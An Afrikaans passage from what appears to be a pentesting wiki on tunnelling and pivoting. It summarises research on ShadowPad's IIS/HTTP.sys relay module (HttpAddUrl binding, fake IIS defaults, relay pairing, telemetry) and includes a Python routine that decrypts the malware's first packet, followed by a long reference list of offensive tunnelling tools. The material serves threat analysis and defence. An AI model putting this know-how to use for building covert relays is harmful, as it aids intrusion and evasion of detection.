## <span class="translation-source-anchor" id="iishttpsys-relay-nodes-via-httpaddurl-shadowpad"></span>IIS-/HTTP.sys-aflosnodusse via `HttpAddUrl` (ShadowPad)

Check Point beskryf ShadowPad se IIS-module as ’n manier om gekompromitteerde webbedieners aan die netwerkrand in agterdeur- en aflosnodusse te omskep deur URL-voorvoegsels met `HttpAddUrl` te bind.<sup>[[3]](#references)</sup>

Dieselfde verslag beskryf die verstekwaardes, jokertekenluisteraars, pakkieteksontsyfering, aflosrye en ontfoutings­telemetrie wat hieronder opgesom word.<sup>[[3]](#references)</sup>

* **Verstekkonfigurasie** – indien die module se JSON-konfigurasie waardes weglaat, gebruik dit geloofwaardige IIS-verstekwaardes (`Server: Microsoft-IIS/10.0`, `DocumentRoot: C:\inetpub\wwwroot`, `ErrorPage: C:\inetpub\custerr\en-US\404.htm`). Só antwoord IIS met die korrekte handelsmerk op gewone verkeer.
* **Jokerteken-onderskepping** – operateurs verskaf ’n kommapuntgeskeide lys URL-voorvoegsels (jokertekens in gasheernaam + pad). Die module roep `HttpAddUrl` vir elke inskrywing aan, sodat HTTP.sys versoeke wat ooreenstem na die kwaadwillige hanteerder stuur; versoeke wat nie ooreenstem nie, val terug op normale IIS-gedrag.
* **Geënkripteerde eerste pakkie** – die eerste twee grepe van die versoekliggaam bevat die saadwaarde vir ’n pasgemaakte 32-bis PRNG. Elke daaropvolgende greep word met die gegenereerde sleutelsyferstroom XOR voordat die protokol ontleed word:

  ```python
  def decrypt_first_packet(buf):
      seed = buf[0] | (buf[1] << 8)
      num = seed & 0xFFFFFFFF
      out = bytearray(buf)
      for i in range(2, len(out)):
          hi = (num >> 16) & 0xFFFF
          num = (hi * 0x7093915D - num * 0x6EA30000 + 0x06B0F0E3) & 0xFFFFFFFF
          out[i] ^= num & 0xFF
      return out
  ```

* **Aflosorkestrasie** – die module hou twee lyste by: “bedieners” (opstroomnodusse) en “kliënte” (afstroomimplante). Inskrywings word verwyder as geen hartklop binne ~30 sekondes ontvang word nie. Wanneer albei lyste nie-leeg is nie, koppel dit die eerste gesonde bediener aan die eerste gesonde kliënt en stuur bloot grepe tussen hul sokkette deur totdat een kant sluit.
* **Ontfoutings-telemetrie** – opsionele aantekening teken die bron-IP, bestemmings-IP en totale aantal aangestuurde grepe vir elke koppeling aan. Ondersoekers het dié leidrade gebruik om die ShadowPad-netwerk, wat oor verskeie slagoffers gestrek het, te rekonstrueer.

---

## <span class="translation-source-anchor" id="other-tools-to-check"></span>Ander nutsmiddels om na te gaan

- [https://github.com/securesocketfunneling/ssf](https://github.com/securesocketfunneling/ssf)
- [https://github.com/z3APA3A/3proxy](https://github.com/z3APA3A/3proxy)

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Skuil in die skaduwees: Versteekte tonnels via QEMU-virtualisering](https://trustedsec.com/blog/hiding-in-the-shadows-covert-tunnels-via-qemu-virtualization)
- [2] [Check Point Research – Voor ToolShell: Verkenning van Storm-2603 se vorige lospryswarebedrywighede](https://research.checkpoint.com/2025/before-toolshell-exploring-storm-2603s-previous-ransomware-operations/)
- [3] [Check Point Research – Binne Ink Dragon: Onthulling van die aflosnetwerk en innerlike werking van ’n geheimsinnige offensiewe operasie](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [Evil-WinRM-leesmy](https://raw.githubusercontent.com/Hackplayers/evil-winrm/master/README.md)
- [5] [Nmap-verwysingsgids: Omseiling van firewall-/IDS-beperkings](https://nmap.org/book/man-bypass-firewalls-ids.html)
- [6] [OpenBSD ssh-handleiding](https://man.openbsd.org/ssh)
- [7] [OpenBSD sshd_config-handleiding](https://man.openbsd.org/sshd_config)
- [8] [OpenSSH 9.6-vrystellingsnotas](https://www.openssh.org/txt/release-9.6)
- [9] [sshuttle-leesmij](https://raw.githubusercontent.com/sshuttle/sshuttle/master/README.rst)
- [10] [Metasploit: Pivotering in Metasploit](https://docs.metasploit.com/docs/using-metasploit/intermediate/pivoting-in-metasploit.html)
- [11] [Metasploit socks_proxy-moduledokumentasie](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/auxiliary/server/socks_proxy.md)
- [12] [Metasploit autoroute-moduledokumentasie](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/post/multi/manage/autoroute.md)
- [13] [Cobalt Strike: SOCKS-instaanbediener](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_socks-proxy.htm)
- [14] [Cobalt Strike: Omgekeerde poortaanstuur](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_reverse-port-forward.htm)
- [15] [reGeorg-leesmij](https://raw.githubusercontent.com/sensepost/reGeorg/master/README.md)
- [16] [Chisel-leesmij](https://raw.githubusercontent.com/jpillora/chisel/master/README.md)
- [17] [Ligolo-ng-vinnige begin](https://docs.ligolo.ng/Quickstart/)
- [18] [Ligolo-ng-luisteraars](https://docs.ligolo.ng/Listeners/)
- [19] [Ligolo-ng plaaslike gasheer](https://docs.ligolo.ng/Localhost/)
- [20] [rpivot README](https://raw.githubusercontent.com/klsecservices/rpivot/master/README.md)
- [21] [socat-handleiding](https://man7.org/linux/man-pages/man1/socat.1.html)
- [22] [PuTTY Plink-handleiding](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter7.html)
- [23] [PuTTY-opdragreëlopsies](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter3.html)
- [24] [Microsoft netsh interface portproxy-opdrag](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface)
- [25] [SocksOverRDP README](https://raw.githubusercontent.com/nccgroup/SocksOverRDP/master/README.md)
- [26] [Proxifier-dokumentasie](https://www.proxifier.com/docs/win-v4/)
- [27] [Proxifier-proksifikasiereëls](https://www.proxifier.com/docs/win-v3/rules.htm)
- [28] [OpenVPN 2.7-handleiding](https://openvpn.net/community-docs/community-articles/openvpn-2-7-manual.html)
- [29] [Cntlm](https://cntlm.sourceforge.net/)
- [30] [YARP README](https://raw.githubusercontent.com/dotnet/yarp/main/README.md)
- [31] [iodine README](https://code.kryo.se/iodine/README.html)
- [32] [dnscat2 README](https://raw.githubusercontent.com/iagox86/dnscat2/master/README.md)
- [33] [dnscat2-powershell README](https://raw.githubusercontent.com/lukebaggett/dnscat2-powershell/master/README.md)
- [34] [proxychains-ng LEESMY](https://raw.githubusercontent.com/rofl0r/proxychains-ng/master/README)
- [35] [proxyresolv](https://github.com/haad/proxychains/blob/master/src/proxyresolv)
- [36] [RFC 1035: Domeinname – implementering en spesifikasie](https://www.rfc-editor.org/rfc/rfc1035)
- [37] [Hans](https://code.gerade.org/hans/)
- [38] [ptunnel-ng LEESMY](https://raw.githubusercontent.com/utoni/ptunnel-ng/master/README.md)
- [39] [ngrok-agent se CLI](https://ngrok.com/docs/agent/cli)
- [40] [ngrok-webinspeksie-koppelvlak](https://ngrok.com/docs/agent/web-inspection-interface)
- [41] [ngrok-virtuele gashere](https://ngrok.com/docs/using-ngrok-with/virtualHosts)
- [42] [ngrok-agentkonfigurasie v2](https://ngrok.com/docs/agent/config/v2)
- [43] [Cloudflare Tunnel-oorsig](https://developers.cloudflare.com/tunnel/)
- [44] [Cloudflare Tunnel-oorsprongparameters](https://developers.cloudflare.com/tunnel/advanced/origin-parameters/)
- [45] [Cloudflare Tunnel-opstelling](https://developers.cloudflare.com/tunnel/setup/)
- [46] [Cloudflare Tunnel-konfigurasielêer](https://developers.cloudflare.com/cloudflare-one/networks/connectors/cloudflare-tunnel/do-more-with-tunnels/local-management/configuration-file/)
- [47] [Cloudflare Tunnel-uitvoerparameters](https://developers.cloudflare.com/tunnel/advanced/run-parameters/)
- [48] [frp-konsepte](https://gofrp.org/en/docs/concepts/)
- [49] [frp XTCP](https://gofrp.org/en/docs/features/xtcp/)
- [50] [frp SSH-tonnelpoort](https://gofrp.org/en/docs/features/common/ssh/)
- [51] [QEMU-netwerkdokumentasie](https://www.qemu.org/docs/master/system/devices/net.html)
- [52] [wstunnel-LEESMY](https://github.com/erebe/wstunnel/blob/main/README.md)
- [53] [NetSPI BOFScale-bronkodebewaarplek](https://github.com/NetSPI/BOFscale)
- [54] [BOFScale: ’n CDN-voorkant-tailnet vanaf ’n BOF-PE](https://www.netspi.com/blog/technical-blog/red-teaming/bofscale-a-cdn-fronted-tailnet-from-a-bof-pe/)
- [55] [Microsoft Learn - Dev Tunnels CLI-opdragte](https://learn.microsoft.com/en-us/azure/developer/dev-tunnels/cli-commands)
- [56] [V-E-O/rdp2tcp](https://github.com/V-E-O/rdp2tcp)
- [57] [Fortra Impacket - atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [58] [NightEagle APT: GhostContainer en tonnelering](https://securelist.com/tr/nighteagle-apt-ghostcontainer-and-tunneling/121323/)
- [59] [FortiGuard Labs - ClingSTUN Linux-agterdeur misbruik openbare STUN-infrastruktuur](https://www.fortinet.com/blog/threat-research/clingstun-linux-backdoor-abuses-public-stun-infrastructure)
- [60] [RFC 8489 - Sessiedeurkruisnutsprogramme vir NAT (STUN)](https://www.rfc-editor.org/rfc/rfc8489.html)
- [61] [RFC 4787 - NAT-gedragsvereistes vir unicast-UDP](https://www.rfc-editor.org/rfc/rfc4787.html)
- [62] [Tailcat-LEESMY](https://github.com/tailscale/tailcat/blob/main/README.md)
- [63] [Malwarebytes - Kothamine-wanware gebruik Tailscale se tailcat om netwerkopsporing te ontduik](https://www.malwarebytes.com/blog/threat-intel/2026/09/kothamine-malware-uses-tailscales-tailcat-to-evade-network-detection)
- [64] [Yggstack-LEESMY](https://github.com/yggdrasil-network/yggstack)
- [65] [Yggdrasil-konfigurasie: verbinding met eweknieë](https://yggdrasil-network.github.io/configuration.html)
- [66] [Yggdrasil-VGV: anonimiteit en eweknieverbindinge](https://yggdrasil-network.github.io/faq.html)
- [67] [ESET Research: MythicRatatoskr-agterdeur met Yggdrasil-ondersteuning](https://www.welivesecurity.com/en/eset-research/mythicratatoskr-yggdrasil-enabled-backdoor-deployed-uac0099-sandworm-collaboration)
- [68] [Check Point Research – Nie Alles Wat Blink Is Goud Nie](https://research.checkpoint.com/2026/not-all-that-glitters-is-gold-tracking-copperdragons-sparrow-framework-around-the-globe/)
